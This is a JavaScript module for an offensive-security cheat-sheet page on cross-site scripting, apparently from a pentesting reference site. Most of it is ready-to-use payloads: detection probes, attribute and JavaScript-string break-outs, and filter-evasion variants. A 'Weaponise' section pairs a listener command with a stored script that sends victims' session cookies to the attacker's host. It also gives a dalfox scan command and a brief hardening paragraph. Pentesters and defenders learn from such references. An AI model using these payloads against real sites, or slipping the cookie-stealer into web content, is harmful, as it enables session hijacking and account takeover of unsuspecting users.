import { h2, h3, p, cmd, code, note } from '../../lib.mjs';

export default {
  slug: 'web_attack/cross_site_scripting',
  title: 'Cross-Site Scripting (XSS)',
  eyebrow: 'inject <script> into the DOM',
  lead: 'Get the application to serve your JavaScript to other users’ browsers. Reflected, stored, or DOM-based.',
  body: [
    h2('Types'),
    p('**Reflected** — payload echoed back in the immediate response (links, search). **Stored** — payload saved and served to every viewer (comments, profiles). **DOM** — client-side JS writes attacker input into a sink (`innerHTML`, `document.write`).'),

    h2('Detect'),
    p('Inject a unique marker and see where/how it lands (inside a tag? an attribute? a script block?). That context decides the payload.'),
    code('<script>alert(document.domain)</script>\n"><script>alert(1)</script>\n\'"><img src=x onerror=alert(1)>', 'payload'),
    h3('Context break-outs'),
    code('In an attribute:   " autofocus onfocus=alert(1) x="\nIn JS string:      \';alert(1)//\nIn a URL/href:     javascript:alert(1)', 'payload'),
    h3('Filter evasion'),
    code('<svg onload=alert(1)>\n<img src=x onerror=alert`1`>\n<body onpageshow=alert(1)>\n<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;">', 'payload'),

    h2('Weaponise — steal a session cookie'),
    p('Start a collector on your box:'),
    cmd('python3 -m http.server $local_port'),
    p('Stored payload that beacons the cookie back:'),
    code('<script>new Image().src="http://$local_ip:$local_port/c?"+document.cookie</script>', 'payload'),
    note('`HttpOnly` cookies are not readable from JS. Then pivot to actions-in-victim-context: CSRF tokens, keylogging, or forcing requests with `fetch()`.'),

    h2('Tooling'),
    cmd('dalfox url "http://$target_ip/search?q=FUZZ"'),
    note('For blind/stored XSS use an out-of-band catcher like [XSS Hunter](https://xsshunter.com/) or your own interactsh listener.'),

    h2('Hardening (blue side)'),
    p('Context-aware output encoding, a strict `Content-Security-Policy`, `HttpOnly`+`Secure`+`SameSite` cookies, and framework auto-escaping (don’t bypass it with `innerHTML`/`dangerouslySetInnerHTML`).'),
  ],
};
